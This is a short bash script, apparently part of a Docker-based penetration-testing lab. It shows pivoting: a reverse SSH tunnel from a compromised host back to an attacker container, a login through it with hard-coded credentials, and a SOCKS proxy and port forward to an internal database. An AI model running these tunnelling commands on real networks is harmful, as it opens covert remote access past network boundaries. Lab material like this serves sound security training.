#!/usr/bin/env bash
# Step 1: Set up an SSH listener on the attacker (it's already running, but ensure it's configured)
docker exec attacker bash -c "apt install -y openssh-server && service ssh start"
# Set a password for the attacker user
docker exec attacker bash -c "echo 'root:attacker' | chpasswd"

# Step 2: From pivot1, establish a REVERSE tunnel back to the attacker
docker exec pivot1 bash -c "ssh -R 4444:localhost:22 -N -f root@172.16.10.5"
# Password: attacker
# This creates a listener on attacker:4444 that connects back to pivot1:22

# Step 3: Now from attacker, SSH through the reverse tunnel
docker exec -it attacker bash
ssh -p 4444 pentest@localhost
# Password: pentest123
# You're now on pivot1!

# Step 4: From this session on pivot1, pivot further into the internal network
ssh -D 9050 -L 5432:172.16.30.50:5432 pentest@172.16.20.200
# Continue as in Lab 1...
